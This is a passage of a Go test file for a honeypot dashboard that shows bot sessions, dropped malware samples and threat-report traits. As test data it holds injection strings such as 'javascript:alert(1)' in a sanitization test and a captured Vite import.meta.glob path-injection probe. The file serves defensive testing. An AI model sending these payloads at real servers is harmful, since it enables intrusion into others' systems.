		Hostname:   "warpgw01",
		OS:         "ArcaOS 5.1.2",
		Arch:       "i386",
		PublicHost: "2001:db8::9",
		SSHPort:    2222,
		TelnetPort: 2323,
	}, "127.0.0.1:45679", "")

	// GET /hosts shows online count, online badges, SSH & Telnet connect links, and offline host after online ones.
	w := httptest.NewRecorder()
	h.ServeHTTP(w, httptest.NewRequest(http.MethodGet, "/hosts", http.NoBody))
	if w.Code != http.StatusOK {
		t.Fatalf("GET /hosts => %d", w.Code)
	}
	body := w.Body.String()
	for _, want := range []string{
		"2 online",
		`class="online-badge"`,
		`href="ssh://198.51.100.44"`,
		`href="telnet://198.51.100.44"`,
		`title="ssh 198.51.100.44"`,
		`title="telnet 198.51.100.44"`,
		`href="ssh://[2001:db8::9]:2222"`,
		`href="telnet://[2001:db8::9]:2323"`,
		`SSH :2222`,
		`Telnet :2323`,
		"shredder",
	} {
		if !strings.Contains(body, want) {
			t.Errorf("GET /hosts missing %q", want)
		}
	}
	if strings.Index(body, "ds5000-01") > strings.Index(body, "shredder") {
		t.Errorf("expected online host ds5000-01 to appear before offline host shredder")
	}
	for _, card := range strings.Split(body, `<article class="card`)[1:] {
		card = strings.SplitN(card, "</article>", 2)[0]
		if strings.Contains(card, "shredder") && (!strings.HasPrefix(card, ` card-offline"`) || strings.Contains(card, `class="tcur"`)) {
			t.Error("offline host should be dimmed and have no cursor")
		}
		if strings.Contains(card, "ds5000-01") && (!strings.HasPrefix(card, ` card-online"`) || !strings.Contains(card, `class="tcur"`)) {
			t.Error("online host should have a cursor and no dimming")
		}
	}

	// GET /hosts?online=1 hides offline hosts.
	wOnline := httptest.NewRecorder()
	h.ServeHTTP(wOnline, httptest.NewRequest(http.MethodGet, "/hosts?online=1", http.NoBody))
	if wOnline.Code != http.StatusOK {
		t.Fatalf("GET /hosts?online=1 => %d", wOnline.Code)
	}
	onlineBody := wOnline.Body.String()
	if !strings.Contains(onlineBody, "ds5000-01") || strings.Contains(onlineBody, "shredder") {
		t.Errorf("GET /hosts?online=1 should include ds5000-01 and exclude offline shredder")
	}

	// GET /host/ds5000-01/ultrix renders online badge and CONNECT section with SSH + Telnet links.
	wHost := httptest.NewRecorder()
	h.ServeHTTP(wHost, httptest.NewRequest(http.MethodGet, "/host/ds5000-01/ultrix", http.NoBody))
	if wHost.Code != http.StatusOK {
		t.Fatalf("GET /host/ds5000-01/ultrix => %d", wHost.Code)
	}
	hostBody := wHost.Body.String()
	for _, want := range []string{
		`class="online-badge"`,
		`<h2>CONNECT</h2>`,
		`href="ssh://198.51.100.44"`,
		`href="telnet://198.51.100.44"`,
		`<code>ssh 198.51.100.44</code>`,
		`<code>telnet 198.51.100.44</code>`,
	} {
		if !strings.Contains(hostBody, want) {
			t.Errorf("GET /host/ds5000-01/ultrix missing %q", want)
		}
	}

	// Strict URI sanitization blocks injection attempts and invalid hosts.
	for _, bad := range []string{"", "0.0.0.0", "javascript:alert(1)", "evil.com/path", "user@host", "bad host", "-leading.example"} {
		if got := connectURI("ssh", bad, 22, 22); got != "" {
			t.Errorf("connectURI(%q) = %q, want empty", bad, got)
		}
	}
	if got := connectURI("ssh", "honeypot.atomdrift.org", 22, 22); got != "ssh://honeypot.atomdrift.org" {
		t.Errorf("connectURI hostname = %q, want ssh://honeypot.atomdrift.org", got)
	}
}

func TestRenameBotAPI(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	sessID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:     "sensor-1",
		SID:        "bot-rename-1",
		Env:        "solaris11",
		Hostname:   "sparky-t4",
		OS:         "Oracle Solaris 11.2",
		Arch:       "sparc64",
		User:       "root",
		AuthMethod: "password",
		RemoteIP:   "203.0.113.55",
		StartTime:  now,
		EndTime:    now.Add(2 * time.Second),
		Events:     []ingest.Event{{TS: now, Kind: "cmd", Input: "id; uname -a", Output: "uid=0\nSunOS\n"}},
	})
	if err != nil {
		t.Fatalf("ingest session: %v", err)
	}
	sess, err := st.GetSession(ctx, sessID)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}
	hash := sess.PersonalityHash
	if err := st.SaveRoast(ctx, &store.Personality{
		Hash:       hash,
		Name:       "The Identity Seeker",
		LatinName:  "Whoamius vulgaris",
		Roast:      "Runs id and uname.",
		LLMOSCount: 1,
	}); err != nil {
		t.Fatalf("save roast: %v", err)
	}
	if err := st.SaveEnvRoast(ctx, hash, "solaris11", "The Identity Seeker meets Solaris 11", "Found SunOS."); err != nil {
		t.Fatalf("save env roast: %v", err)
	}

	srv, err := New(Config{
		Store:     st,
		Tokens:    map[string]string{"bots-secret-token": "sensor-1"},
		PublicURL: "https://bots.atomdrift.org",
	})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	h := srv.Handler()

	doReq := func(method, path, token, body string) *httptest.ResponseRecorder {
		t.Helper()
		req := httptest.NewRequest(method, path, strings.NewReader(body))
		if token != "" {
			req.Header.Set("Authorization", "Bearer "+token)
		}
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		return rec
	}

	// Auth failures.
	if rec := doReq(http.MethodPost, "/api/v1/bots/"+hash, "", `{"name":"Renamed"}`); rec.Code != http.StatusUnauthorized {
		t.Fatalf("missing token status = %d, want 401", rec.Code)
	}
	if rec := doReq(http.MethodPost, "/api/v1/bots/"+hash, "wrong-token", `{"name":"Renamed"}`); rec.Code != http.StatusUnauthorized {
		t.Fatalf("wrong token status = %d, want 401", rec.Code)
	}

	// Method / path / validation failures.
	if rec := doReq(http.MethodGet, "/api/v1/bots/"+hash, "bots-secret-token", ""); rec.Code != http.StatusMethodNotAllowed {
		t.Fatalf("GET status = %d, want 405", rec.Code)
	}
	if rec := doReq(http.MethodPost, "/api/v1/bots/"+hash+"/other", "bots-secret-token", `{"name":"Renamed"}`); rec.Code != http.StatusNotFound {
		t.Fatalf("bad subpath status = %d, want 404", rec.Code)
	}
	if rec := doReq(http.MethodPost, "/api/v1/bots/doesnotexist", "bots-secret-token", `{"name":"Renamed"}`); rec.Code != http.StatusNotFound {
		t.Fatalf("unknown hash status = %d, want 404", rec.Code)
	}
	for _, badBody := range []string{
		`{}`,
		`{"name":"   "}`,
		`{"name":"line1\nline2"}`,
		`{"name":"` + strings.Repeat("a", maxBotNameRunes+1) + `"}`,
		`not json`,
	} {
		if rec := doReq(http.MethodPost, "/api/v1/bots/"+hash, "bots-secret-token", badBody); rec.Code != http.StatusBadRequest {
			t.Fatalf("bad body %q status = %d, want 400", badBody, rec.Code)
		}
	}

	// Valid PATCH /api/v1/bots/{hash}.
	rec := doReq(http.MethodPatch, "/api/v1/bots/"+hash, "bots-secret-token", `{"name":"  The SunOS Skeptic  "}`)
	if rec.Code != http.StatusOK {
		t.Fatalf("PATCH rename status = %d: %s", rec.Code, rec.Body.String())
	}
	var resp struct {
		Hash         string `json:"hash"`
		PreviousName string `json:"previous_name"`
		Name         string `json:"name"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode rename response: %v", err)
	}
	if resp.Hash != hash || resp.PreviousName != "The Identity Seeker" || resp.Name != "The SunOS Skeptic" {
		t.Fatalf("unexpected rename response: %+v", resp)
	}

	// Bot page and session page immediately show the renamed bot.
	botPage := httptest.NewRecorder()
	h.ServeHTTP(botPage, httptest.NewRequest(http.MethodGet, "/bot/"+hash, http.NoBody))
	if botPage.Code != http.StatusOK || !strings.Contains(botPage.Body.String(), "The SunOS Skeptic") {
		t.Fatalf("GET /bot/%s missing new name (status=%d)", hash, botPage.Code)
	}
	sessPage := httptest.NewRecorder()
	h.ServeHTTP(sessPage, httptest.NewRequest(http.MethodGet, "/s/"+sessID, http.NoBody))
	if sessPage.Code != http.StatusOK || !strings.Contains(sessPage.Body.String(), "The SunOS Skeptic meets Solaris 11") {
		t.Fatalf("GET /s/%s missing updated encounter title (status=%d)", sessID, sessPage.Code)
	}

	// POST /api/v1/bots/{hash}/rename also works.
	rec2 := doReq(http.MethodPost, "/api/v1/bots/"+hash+"/rename", "bots-secret-token", `{"name":"The SPARC Surprised"}`)
	if rec2.Code != http.StatusOK {
		t.Fatalf("POST /rename status = %d: %s", rec2.Code, rec2.Body.String())
	}
	if err := json.Unmarshal(rec2.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode second rename response: %v", err)
	}
	if resp.PreviousName != "The SunOS Skeptic" || resp.Name != "The SPARC Surprised" {
		t.Fatalf("unexpected second rename response: %+v", resp)
	}

	// Even with AllowUnauthIngest enabled, renaming must reject requests when no API token is configured.
	unauthSrv, err := New(Config{
		Store:             st,
		AllowUnauthIngest: true,
		PublicURL:         "https://bots.atomdrift.org",
	})
	if err != nil {
		t.Fatalf("new unauth server: %v", err)
	}
	unauthRec := httptest.NewRecorder()
	unauthSrv.Handler().ServeHTTP(unauthRec, httptest.NewRequest(http.MethodPost, "/api/v1/bots/"+hash, strings.NewReader(`{"name":"Nope"}`)))
	if unauthRec.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401 when no tokens configured even with AllowUnauthIngest, got %d", unauthRec.Code)
	}
}

func TestRegenerateBotAPI(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	olderID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:     "sensor-1",
		SID:        "regen-old",
		Env:        "solaris11",
		Hostname:   "sparky-t4",
		OS:         "Oracle Solaris 11.2",
		Arch:       "sparc64",
		User:       "root",
		AuthMethod: "password",
		Password:   "123456",
		RemoteIP:   "203.0.113.60",
		StartTime:  now.Add(-time.Hour),
		EndTime:    now.Add(-time.Hour + time.Second),
		Events:     []ingest.Event{{TS: now.Add(-time.Hour), Kind: "cmd", Input: "uname -a", Output: "not found\n", ExitCode: 127}},
	})
	if err != nil {
		t.Fatalf("ingest older session: %v", err)
	}
	newerID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:     "sensor-1",
		SID:        "regen-new",
		Env:        "freebsd-amd64",
		Hostname:   "beastie-01",
		OS:         "FreeBSD 15.1",
		Arch:       "amd64",
		User:       "admin",
		AuthMethod: "password",
		Password:   "unique-pass-1",
		RemoteIP:   "203.0.113.61",
		StartTime:  now.Add(-5 * time.Second),
		EndTime:    now,
		Events:     []ingest.Event{{TS: now, Kind: "cmd", Input: "uname -a", Output: "FreeBSD\n", ExitCode: 0}},
	})
	if err != nil {
		t.Fatalf("ingest newer session: %v", err)
	}

	sess, err := st.GetSession(ctx, olderID)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}
	hash := sess.PersonalityHash
	if err := st.SaveRoast(ctx, &store.Personality{Hash: hash, Name: "Old Bot", Roast: "Old roast.", LLMOSCount: 2}); err != nil {
		t.Fatalf("save roast: %v", err)
	}

	srv, err := New(Config{
		Store:     st,
		Tokens:    map[string]string{"bots-secret-token": "sensor-1"},
		PublicURL: "https://bots.atomdrift.org",
	})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	h := srv.Handler()

	doReq := func(method, path, token, body string) *httptest.ResponseRecorder {
		t.Helper()
		req := httptest.NewRequest(method, path, strings.NewReader(body))
		if token != "" {
			req.Header.Set("Authorization", "Bearer "+token)
		}
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		return rec
	}

	// Auth and method guards.
	if rec := doReq(http.MethodPost, "/api/v1/bots/"+hash+"/regenerate", "", `{}`); rec.Code != http.StatusUnauthorized {
		t.Fatalf("missing token status = %d, want 401", rec.Code)
	}
	if rec := doReq(http.MethodGet, "/api/v1/bots/"+hash+"/regenerate", "bots-secret-token", ""); rec.Code != http.StatusMethodNotAllowed {
		t.Fatalf("GET status = %d, want 405", rec.Code)
	}
	if rec := doReq(http.MethodPost, "/api/v1/bots/doesnotexist/regenerate", "bots-secret-token", ""); rec.Code != http.StatusNotFound {
		t.Fatalf("unknown bot status = %d, want 404", rec.Code)
	}

	// Bad body / hint / session_id validation.
	for _, badBody := range []string{
		`not json`,
		`{"hint":"bad\nnewline"}`,
		`{"hint":"` + strings.Repeat("h", maxBotHintRunes+1) + `"}`,
		`{"session_id":"not-a-real-session"}`,
	} {
		if rec := doReq(http.MethodPost, "/api/v1/bots/"+hash+"/regenerate", "bots-secret-token", badBody); rec.Code != http.StatusBadRequest {
			t.Fatalf("bad body %q status = %d, want 400", badBody, rec.Code)
		}
	}

	// Empty body works and selects the most recent session.
	recEmpty := doReq(http.MethodPost, "/api/v1/bots/"+hash+"/regenerate", "bots-secret-token", "")
	if recEmpty.Code != http.StatusAccepted {
		t.Fatalf("empty body regenerate status = %d: %s", recEmpty.Code, recEmpty.Body.String())
	}
	var resp struct {
		Hash       string `json:"hash"`
		SessionID  string `json:"session_id"`
		Hint       string `json:"hint"`
		Status     string `json:"status"`
		LLMEnabled bool   `json:"llm_enabled"`
	}
	if err := json.Unmarshal(recEmpty.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode empty regenerate response: %v", err)
	}
	if resp.Hash != hash || resp.SessionID != newerID || resp.Status != "pending" || resp.Hint != "" {
		t.Fatalf("unexpected empty regenerate response: %+v", resp)
	}

	// Alias /roast with hint persists hint and latest session.
	recHint := doReq(http.MethodPost, "/api/v1/bots/"+hash+"/roast", "bots-secret-token", `{"hint":"  call out the uname habit  "}`)
	if recHint.Code != http.StatusAccepted {
		t.Fatalf("POST /roast status = %d: %s", recHint.Code, recHint.Body.String())
	}
	if err := json.Unmarshal(recHint.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode /roast response: %v", err)
	}
	if resp.SessionID != newerID || resp.Hint != "call out the uname habit" || resp.Status != "pending" {
		t.Fatalf("unexpected /roast response: %+v", resp)
	}
	p, err := st.GetPersonality(ctx, hash)
	if err != nil {
		t.Fatalf("get personality: %v", err)
	}
	if p.LLMStatus != "pending" || p.LLMSessionID != newerID || p.LLMHint != "call out the uname habit" {
		t.Fatalf("unexpected stored personality state: %+v", p)
	}
}

func TestSessionAndFileBeamlineDescriptionsAndHoneypots(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if closeErr := st.Close(); closeErr != nil {
			t.Errorf("close store: %v", closeErr)
		}
	})

	srv, err := New(Config{Store: st, PublicURL: "https://bots.atomdrift.org"})
	if err != nil {
		t.Fatalf("new web server: %v", err)
	}
	h := srv.Handler()

	const (
		shaReason   = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
		shaFindings = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
	)
	now := time.Now().UTC().Truncate(time.Second)

	sessID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s-redstar",
		SID:       "kaesong-1",
		Env:       "redstar",
		Hostname:  "kaesong-srv01",
		OS:        "Red Star OS 3.0 Server (Kaesong) i686",
		Arch:      "i686",
		User:      "root",
		RemoteIP:  "192.0.2.10",
		StartTime: now,
		EndTime:   now.Add(5 * time.Second),
		Samples: []ingest.Sample{
			{
				TS:       now.Add(time.Second),
				SHA256:   shaReason,
				Size:     512,
				FileType: "ELF 64-bit x86_64",
				Op:       "write",
				Path:     "/bin/probe",
				Verdict:  `{"status":"analyzed","severity":"hostile","reason":"Packed loader with encryption"}`,
			},
			{
				TS:       now.Add(2 * time.Second),
				SHA256:   shaFindings,
				Size:     348,
				FileType: "ELF 32-bit x86",
				Op:       "write",
				Path:     "/bin/probe32",
				Verdict:  `{"status":"analyzed","severity":"benign","findings":[{"id":"intel/feed/malicious","crit":4,"desc":"Cited as malicious by one threat intelligence feed."}]}`,
			},
		},
	})
	if err != nil {
		t.Fatalf("ingest kaesong session: %v", err)
	}

	otherDrops := []struct {
		sid, sensor, env, host, osName, ip string
	}{
		{"aix-1", "s-aix", "aix73", "p9-lpar01", "IBM AIX 7.3", "192.0.2.11"},
		{"aix-2", "s-aix", "aix73", "p9-lpar01", "IBM AIX 7.3", "192.0.2.12"},
		{"py-1", "s-py", "redstar", "pyongyang-srv01", "Red Star OS 3.0 Server (Pyongyang) x86_64", "192.0.2.13"},
	}
	for i, d := range otherDrops {
		_, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
			Sensor:    d.sensor,
			SID:       d.sid,
			Env:       d.env,
			Hostname:  d.host,
			OS:        d.osName,
			User:      "root",
			RemoteIP:  d.ip,
			StartTime: now.Add(time.Duration(i+1) * time.Minute),
			EndTime:   now.Add(time.Duration(i+1)*time.Minute + 2*time.Second),
			Samples: []ingest.Sample{
				{
					TS:       now.Add(time.Duration(i+1)*time.Minute + time.Second),
					SHA256:   shaReason,
					Size:     512,
					FileType: "ELF 64-bit x86_64",
					Op:       "write",
					Path:     fmt.Sprintf("/tmp/drop-%d", i),
				},
			},
		})
		if err != nil {
			t.Fatalf("ingest other drop %s: %v", d.sid, err)
		}
	}

	get := func(path string) string {
		t.Helper()
		w := httptest.NewRecorder()
		h.ServeHTTP(w, httptest.NewRequest(http.MethodGet, path, http.NoBody))
		if w.Code != http.StatusOK {
			t.Fatalf("GET %s: status=%d body=%s", path, w.Code, w.Body.String())
		}
		return w.Body.String()
	}

	sessHTML := get("/s/" + sessID)
	for _, want := range []string{
		`class="session-files"`,
		`href="/file/` + shaReason + `"`,
		"dropped 4×",
		`Also uploaded to <a href="/host/p9-lpar01/aix73" title="IBM AIX 7.3">p9-lpar01</a> (2×), <a href="/host/pyongyang-srv01/redstar" title="Red Star OS 3.0 Server (Pyongyang) x86_64">pyongyang-srv01</a> (1×)`,
	} {
		if !strings.Contains(sessHTML, want) {
			t.Errorf("GET /s/%s missing %q", sessID, want)
		}
	}
	for _, unwanted := range []string{"Packed loader with encryption", "Cited as malicious by one threat intelligence feed."} {
		if strings.Contains(sessHTML, unwanted) {
			t.Errorf("GET /s/%s includes file analysis %q", sessID, unwanted)
		}
	}
	if strings.Contains(sessHTML, "Also uploaded to") && strings.Contains(sessHTML, `Also uploaded to <a href="/host/kaesong-srv01`) {
		t.Errorf("GET /s/%s listed current honeypot under Also uploaded to", sessID)
	}

	hostHTML := get("/host/kaesong-srv01/redstar")
	for _, want := range []string{
		"Packed loader with encryption",
		"Cited as malicious by one threat intelligence feed.",
		"dropped 4×",
		`p9-lpar01</a> (2×)`,
		`pyongyang-srv01</a> (1×)`,
	} {
		if !strings.Contains(hostHTML, want) {
			t.Errorf("GET /host/kaesong-srv01/redstar missing %q", want)
		}
	}

	filesHTML := get("/files?shape=none")
	for _, want := range []string{
		"Packed loader with encryption",
		"Cited as malicious by one threat intelligence feed.",
		`Uploaded to <a href="/host/p9-lpar01/aix73"`,
		`kaesong-srv01</a> (1×)`,
	} {
		if !strings.Contains(filesHTML, want) {
			t.Errorf("GET /files missing %q", want)
		}
	}

	fileHTML := get("/file/" + shaReason)
	for _, want := range []string{
		"Packed loader with encryption",
		`p9-lpar01</a> (2×)`,
		`kaesong-srv01</a> (1×)`,
		`pyongyang-srv01</a> (1×)`,
	} {
		if !strings.Contains(fileHTML, want) {
			t.Errorf("GET /file/%s missing %q", shaReason, want)
		}
	}
}

type testRoundTripFunc func(*http.Request) (*http.Response, error)

func (f testRoundTripFunc) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

func TestFileDetailFetchesAndCachesAtomdriftReport(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if closeErr := st.Close(); closeErr != nil {
			t.Errorf("close store: %v", closeErr)
		}
	})

	const sha = "cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc"
	now := time.Now().UTC().Truncate(time.Second)
	_, _, err = st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "report-1",
		Env:       "redstar",
		Hostname:  "kaesong-srv01",
		OS:        "Red Star OS 3.0",
		User:      "root",
		RemoteIP:  "192.0.2.50",
		StartTime: now,
		EndTime:   now.Add(2 * time.Second),
		Samples: []ingest.Sample{
			{
				TS:       now.Add(time.Second),
				SHA256:   sha,
				Size:     512,
				FileType: "ELF 64-bit x86_64",
				Op:       "write",
				Path:     "/bin/probe",
				Verdict:  `{"status":"analyzed","severity":"hostile","findings":[{"id":"intel/feed/malicious","crit":4,"desc":"Cited by threat feed"}]}`,
			},
		},
	})
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}

	var fetches int
	const reportBody = `{
		"llm": {"interpretation": "SSH credential-stealing botnet malware", "grade": "hostile", "conf": 0.999, "model": "Qwen/Qwen4-35B-A3B-FP8"},
		"ml": {"prob": 0.998, "version": "v20.20", "analyzed_at": "2026-12-08T05:31:30Z"},
		"raw": {"files": [{"depth": 0, "mol": "O(As)H6", "risk": 491, "traits": [
			{"id": "objectives/credential-access/cracking/password/remote-service::iot-ssh-bruteforce-wordlist", "crit": 5, "conf": 0.95, "desc": "SSH password list with credential reporting", "atk": "T1110.001"},
			{"id": "micro-behaviors/process/fd/stdio::stdout-write-syscall", "crit": 3, "conf": 0.95, "desc": "Writes standard output via direct syscall"}
		]}]}
	}`
	reportClient := &atomdrift.ReportClient{
		BaseURL: "https://sha256.is",
		HTTP: &http.Client{Transport: testRoundTripFunc(func(r *http.Request) (*http.Response, error) {
			fetches++
			if r.URL.Path != "/"+sha+".json" {
				return &http.Response{
					StatusCode: http.StatusNotFound,
					Header:     make(http.Header),
					Body:       io.NopCloser(strings.NewReader("not found")),
				}, nil
			}
			return &http.Response{
				StatusCode: http.StatusOK,
				Header:     http.Header{"Content-Type": []string{"application/json"}},
				Body:       io.NopCloser(strings.NewReader(reportBody)),
			}, nil
		})},
	}

	srv, err := New(Config{
		Store:        st,
		PublicURL:    "https://bots.atomdrift.org",
		ReportClient: reportClient,
	})
	if err != nil {
		t.Fatalf("new web server: %v", err)
	}
	h := srv.Handler()

	for range 2 {
		w := httptest.NewRecorder()
		h.ServeHTTP(w, httptest.NewRequest(http.MethodGet, "/file/"+sha, http.NoBody))
		if w.Code != http.StatusOK {
			t.Fatalf("GET /file/%s: status=%d body=%s", sha, w.Code, w.Body.String())
		}
		body := w.Body.String()
		for _, want := range []string{
			"SSH credential-stealing botnet malware",
			"Qwen/Qwen4-35B-A3B-FP8",
			"99.8%",
			"O(As)H6",
			"491",
			"<h2>TOP TRAITS</h2>",
			"SSH password list with credential reporting",
			"T1110.001",
			"Writes standard output via direct syscall",
		} {
			if !strings.Contains(body, want) {
				t.Errorf("GET /file/%s missing %q", sha, want)
			}
		}
	}
	if fetches != 1 {
		t.Errorf("report fetches = %d, want 1 (second request should use SQLite cache)", fetches)
	}
}

func TestFilesPageShowsReasonOrTopThreeTraits(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if closeErr := st.Close(); closeErr != nil {
			t.Errorf("close store: %v", closeErr)
		}
	})

	const (
		shaReason = "dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd"
		shaTraits = "eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee"
	)
	now := time.Now().UTC().Truncate(time.Second)
	_, _, err = st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "files-list-1",
		Env:       "redstar",
		Hostname:  "kaesong-srv01",
		OS:        "Red Star OS 3.0",
		User:      "root",
		RemoteIP:  "192.0.2.60",
		StartTime: now,
		EndTime:   now.Add(2 * time.Second),
		Samples: []ingest.Sample{
			{
				TS:       now.Add(time.Second),
				SHA256:   shaReason,
				Size:     1024,
				FileType: "ELF 64-bit x86_64",
				Op:       "write",
				Path:     "/tmp/loader",
				Verdict:  `{"status":"analyzed","severity":"hostile"}`,
			},
			{
				TS:       now.Add(2 * time.Second),
				SHA256:   shaTraits,
				Size:     512,
				FileType: "ELF 64-bit x86_64",
				Op:       "write",
				Path:     "/bin/probe",
				Verdict:  `{"status":"analyzed","severity":"benign","findings":[{"id":"intel/feed/malicious","crit":4,"desc":"Cited by one threat feed"}]}`,
			},
		},
	})
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}

	reports := map[string]string{
		"/" + shaReason + ".json": `{
			"llm": {"interpretation": "Packed loader with encryption", "grade": "hostile", "conf": 0.99},
			"raw": {"files": [{"depth": 0, "risk": 100, "traits": [
				{"id": "objectives/anti-static/pack::pack-v3", "crit": 5, "conf": 0.99, "desc": "Should not replace reason"}
			]}]}
		}`,
		"/" + shaTraits + ".json": `{
			"ml": {"prob": 0.19, "version": "v18.18"},
			"raw": {"files": [{"depth": 0, "risk": 9, "traits": [
				{"id": "micro-behaviors/process/fd/stdio::stdout-write-syscall", "crit": 3, "conf": 0.95, "desc": "Writes stdout via syscall"},
				{"id": "micro-behaviors/os/syscall/raw::nolibc", "crit": 3, "conf": 0.90, "desc": "Small syscall binary"},
				{"id": "metadata/binary/layout/size::micro-elf", "crit": 3, "conf": 1.00, "desc": "Fourth trait should be omitted"}
			]}]}
		}`,
	}
	reportClient := &atomdrift.ReportClient{
		BaseURL: "https://sha256.is",
		HTTP: &http.Client{Transport: testRoundTripFunc(func(r *http.Request) (*http.Response, error) {
			body, ok := reports[r.URL.Path]
			if !ok {
				return &http.Response{
					StatusCode: http.StatusNotFound,
					Header:     make(http.Header),
					Body:       io.NopCloser(strings.NewReader("not found")),
				}, nil
			}
			return &http.Response{
				StatusCode: http.StatusOK,
				Header:     http.Header{"Content-Type": []string{"application/json"}},
				Body:       io.NopCloser(strings.NewReader(body)),
			}, nil
		})},
	}

	srv, err := New(Config{
		Store:        st,
		PublicURL:    "https://bots.atomdrift.org",
		ReportClient: reportClient,
	})
	if err != nil {
		t.Fatalf("new web server: %v", err)
	}
	if got := srv.RefreshPendingReports(ctx, 10); got != 2 {
		t.Fatalf("RefreshPendingReports = %d, want 2", got)
	}

	w := httptest.NewRecorder()
	srv.Handler().ServeHTTP(w, httptest.NewRequest(http.MethodGet, "/files?shape=none", http.NoBody))
	if w.Code != http.StatusOK {
		t.Fatalf("GET /files: status=%d body=%s", w.Code, w.Body.String())
	}
	body := w.Body.String()
	for _, want := range []string{
		"Packed loader with encryption",
		"Cited by one threat feed",
		"Writes stdout via syscall",
		"Small syscall binary",
	} {
		if !strings.Contains(body, want) {
			t.Errorf("GET /files missing %q", want)
		}
	}
	for _, unwanted := range []string{
		"Should not replace reason",
		"Fourth trait should be omitted",
	} {
		if strings.Contains(body, unwanted) {
			t.Errorf("GET /files should not contain %q", unwanted)
		}
	}
}

func TestBotDetailRedesignHTTP(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if closeErr := st.Close(); closeErr != nil {
			t.Errorf("close store: %v", closeErr)
		}
	})

	now := time.Now().UTC().Add(-10 * time.Minute).Truncate(time.Second)

	// Single-OS HTTP bot with a huge URL payload, signature move, and simulated daemon user ("dev").
	longPath := "/@id/__vite-browser-external:%60);%7D%7D);%0Aimport.meta.glob(" + strings.Repeat("%22/src/mod.js%22,%7B%7D,", 25) + ")"
	httpID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s-dfly",
		SID:           "http-vite-1",
		Env:           "dragonflybsd",
		Hostname:      "dfly-01",
		OS:            "DragonFly BSD 6.4.0-RELEASE x86_64",
		Arch:          "x86_64",
		User:          "dev",
		AuthMethod:    "http/vite",
		RemoteAddr:    "64.227.160.128:51234",
		RemoteIP:      "64.227.160.128",
		StartTime:     now,
		EndTime:       now.Add(500 * time.Millisecond),
		ClientVersion: "Mozilla/5.0",
		Events: []ingest.Event{
			{TS: now, Kind: "http", Input: "GET " + longPath, Output: "GET " + longPath + " HTTP/1.1\r\nHost: example\r\n\r\n"},
		},
	})
	if err != nil {
		t.Fatalf("ingest http bot: %v", err)
	}
	httpSess, err := st.GetSession(ctx, httpID)
	if err != nil {
		t.Fatalf("get http session: %v", err)
	}
	httpHash := httpSess.PersonalityHash
	if err := st.SaveRoast(ctx, &store.Personality{
		Hash:          httpHash,
		Name:          "Glob-Smuggling Vite Parasite",
		LatinName:     "Globus quaesitor",
		Archetype:     "Build-tool opportunist",
		Roast:         "Redundant long roast paragraph that should give way to the signature move.",
		SignatureMove: "Hiding a base64 probe inside an import.meta.glob key.",
		LLMOSCount:    1,
	}); err != nil {
		t.Fatalf("save http roast: %v", err)
	}

	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	httpRec := httptest.NewRecorder()
	srv.Handler().ServeHTTP(httpRec, httptest.NewRequest(http.MethodGet, "/bot/"+httpHash, http.NoBody))
	if httpRec.Code != http.StatusOK {
		t.Fatalf("GET /bot/%s => %d", httpHash, httpRec.Code)
	}
	httpBody := httpRec.Body.String()
	for _, want := range []string{
		"Hiding a base64 probe inside an import.meta.glob key.",
		"<h2>PLAYBOOK</h2>",
		"playbook-1",
		`<details class="playbook-panel playbook-fold">`,
		"<h2>SIGHTINGS</h2>",
		`class="rows bot-sightings"`,
		"<thead>",
		`<td class="col-login"><span class="muted">http</span></td>`,
	} {
		if !strings.Contains(httpBody, want) {
